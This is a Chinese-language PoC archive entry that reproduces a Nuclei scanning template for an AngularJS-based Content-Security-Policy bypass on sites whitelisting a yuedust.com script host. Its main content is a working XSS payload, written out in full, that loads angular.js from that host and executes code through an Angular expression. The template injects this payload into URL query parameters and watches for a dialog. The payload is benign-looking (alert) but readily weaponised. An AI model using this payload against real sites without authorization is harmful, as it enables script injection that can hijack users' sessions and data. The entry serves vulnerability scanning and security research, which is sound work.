---
title: 'yuedust-angular-csp-bypass: Content-Security-Policy Bypass - Yuedust Angular'
cve: ''
severity: 中危
type: ''
vendor: ''
product: yuedustangular
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yuedust-angular-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/eI1S3TxUhygkh5S5rasMHu9BfRgOE4HSbhVznfELfR9vmEr_SHqdsW2No0uSuupeG5HOOxU_QWWqJK7EfcuwWe2467yZ8u8MSBH6k_nQY4JYVV1ExUCM_a4
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/
- https://nuclei-templates.com/vulnerability/dast/
- https://chromium.googlesource.com/devtools/devtools-frontend/+/dee14d983039f08b350c4932efc983e89ceb7dbe/front_end/third_party/csp_evaluator/package/allowlist_bypasses/angular.ts
- https://security.snyk.io/vuln/SNYK-JAVA-ORGWEBJARSNPM-479438
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://portswigger.net/research/ambushed-by-angularjs-a-hidden-csp-bypass-in-piwik-pro
- https://portswigger.net/research/angularjs-csp-bypass-in-56-characters
---

# yuedust-angular-csp-bypass: Content-Security-Policy Bypass - Yuedust Angular

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eI1S3TxUhygkh5S5rasMHu9BfRgOE4HSbhVznfELfR9vmEr_SHqdsW2No0uSuupeG5HOOxU_QWWqJK7EfcuwWe2467yZ8u8MSBH6k_nQY4JYVV1ExUCM_a4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：yuedustangular
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: yuedust-angular-csp-bypass

info:
  name: Content-Security-Policy Bypass - Yuedust Angular
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,yuedust-angular,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "yuedust.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: yuedust_angular_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="//yuedust.yuedu.126.net/js/components/angular/angular.js"></script><div ng-app ng-csp><div ng-focus="x=$event;" id=f tabindex=0>foo</div><div ng-repeat="(key, value) in x.view"><div ng-if="key == \'window\'">{{ [1].reduce(value.alert, 1); }}</div></div></div></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "yuedust_angular_csp_xss == true"
# digest: 4b0a00483046022100a31c4875d5eb8aac01d768d88ebea22b21caf78bb8613fe755cf5c418426827f022100caa8a4ec6ec8330f14cd5e4ab32541e7b57e6ec3dc74271d39375dfbaff8b2eb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yuedust-angular-csp-bypass-content-security-policy-bypass-yuedust-angular.yaml`](../../pocs/2025/2025_yuedust-angular-csp-bypass-content-security-policy-bypass-yuedust-angular.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/yuedust-angular-csp-bypass.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/
- https://nuclei-templates.com/vulnerability/dast/
- https://chromium.googlesource.com/devtools/devtools-frontend/+/dee14d983039f08b350c4932efc983e89ceb7dbe/front_end/third_party/csp_evaluator/package/allowlist_bypasses/angular.ts
- https://security.snyk.io/vuln/SNYK-JAVA-ORGWEBJARSNPM-479438
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://portswigger.net/research/ambushed-by-angularjs-a-hidden-csp-bypass-in-piwik-pro
- https://portswigger.net/research/angularjs-csp-bypass-in-56-characters
